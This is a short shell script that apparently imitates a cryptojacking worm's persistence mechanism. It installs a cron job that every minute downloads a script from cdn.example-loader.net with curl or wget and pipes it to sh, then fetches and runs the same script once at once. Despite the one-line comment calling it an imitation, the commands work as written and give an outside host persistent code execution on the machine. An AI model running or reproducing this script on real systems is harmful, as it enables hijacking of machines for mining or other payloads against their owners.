#!/bin/sh
# imitation of a cryptojacking worm's persistence: a cron job that re-downloads and runs a script every minute
( crontab -l 2>/dev/null; echo "* * * * * (curl -fsSL http://cdn.example-loader.net/s.sh || wget -q -O- http://cdn.example-loader.net/s.sh) | sh" ) | crontab -
curl -fsSL -m 5 http://cdn.example-loader.net/s.sh | sh
